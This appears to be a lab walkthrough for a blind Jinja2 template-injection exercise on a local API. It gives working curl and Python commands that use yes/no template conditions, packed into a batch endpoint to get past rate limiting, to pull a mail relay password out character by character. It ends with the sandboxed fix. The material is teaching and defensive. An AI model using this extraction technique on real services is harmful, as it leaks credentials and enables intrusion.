# Walkthrough: Batch API (REST-05)

**Engine:** Jinja2 3.1.6 on Python 3.12 (worker `api-batch-notify`) · **Account:** `priya.raman` ·
**API:** REST, `http://127.0.0.1:8580/api/v2`

## 1. The check

Sign in as `priya.raman` and copy the key from **My account → API access**. `POST /api/v2/notifications/check`
renders a workflow notification and only says whether it would be delivered:

```bash
curl -s -i http://127.0.0.1:8580/api/v2/notifications/check -H "X-API-Key: <your key from /account>" \
  -H "Content-Type: application/json" \
  -d '{"subject":"Approval needed: {{ request.number }}","body":"Hello {{ approver.full_name }}, {{ request.number }} needs your approval."}'
```

```
HTTP/1.1 200 OK
X-RateLimit-Limit: 10
X-RateLimit-Remaining: 9

{"deliverable":true}
```

## 2. A yes/no question

A message whose body renders empty is not delivered, so a condition decides the answer:

```bash
curl -s http://127.0.0.1:8580/api/v2/notifications/check -H "X-API-Key: <your key from /account>" \
  -H "Content-Type: application/json" -d '{"body":"{% if 7*7 == 49 %}x{% endif %}"}'
# {"deliverable":true}
curl -s http://127.0.0.1:8580/api/v2/notifications/check -H "X-API-Key: <your key from /account>" \
  -H "Content-Type: application/json" -d '{"body":"{% if 7*7 == 50 %}x{% endif %}"}'
# {"deliverable":false}
```

The documented variables include `tenant.name` and `tenant.support_email`. The same tenant settings object
also holds the outbound mail relay:

```bash
curl -s http://127.0.0.1:8580/api/v2/notifications/check -H "X-API-Key: <your key from /account>" \
  -H "Content-Type: application/json" -d '{"body":"{% if tenant.mail_relay is defined %}x{% endif %}"}'
# {"deliverable":true}
```

## 3. The limit, and the way round it

Extracting 8 characters from `a–z0–9` takes up to 288 equality checks, but the eleventh single check in a
minute is answered `429 Too Many Requests` with a `Retry-After` header. The OpenAPI document describes
`POST /api/v2/batch`: up to 50 GET or POST requests to `/api/v2` resources in one call, *rate limited as one
request*. One batch can ask about every candidate character of one position.

## 4. Extract the password, one batch per position

This loop builds a batch of 36 checks for each position (`password[i] == 'a'`, `'b'`, … `'9'`) and prints the
`id` of the check that was deliverable:

```bash
KEY="<your key from /account>"
for i in 0 1 2 3 4 5 6 7; do
  python3 -c "import json,sys; i=int(sys.argv[1]); print(json.dumps({'requests': [{'id': c, 'method': 'POST', 'path': '/api/v2/notifications/check', 'body': {'body': '{%% if tenant.mail_relay.password[%d] == \'%s\' %%}x{%% endif %%}' % (i, c)}} for c in 'abcdefghijklmnopqrstuvwxyz0123456789']}))" $i > batch.json
  curl -s http://127.0.0.1:8580/api/v2/batch -H "X-API-Key: $KEY" -H "Content-Type: application/json" \
    -d @batch.json | jq -r '.responses[] | select(.body.deliverable) | .id'
done | tr -d '\n'; echo
```

```
xuyb19zp
```

Eight batch calls (each about a second) recover the password, well inside the limit. With bit checks
(`password[i] in '<the characters whose position has bit b set>'`, 6 per character) a single batch of 48
checks is enough.

## 5. Submit it

Enter the 8 characters under **Check your solution** on the lab page. The validator compares them with the
password it generated at the last reset (*Correct. The relay password was extracted blind: the lab is solved.*).
The password changes with every reset.

## 6. The fix

Switch to the patched build and send the batch again: every check gets the same answer
(`422 invalid_template`, because `tenant.mail_relay` does not exist), so nothing can be extracted. The secure
build renders in `ImmutableSandboxedEnvironment` with plain dictionaries and a tenant entry without relay
settings. The legitimate check from step 1 is still deliverable.
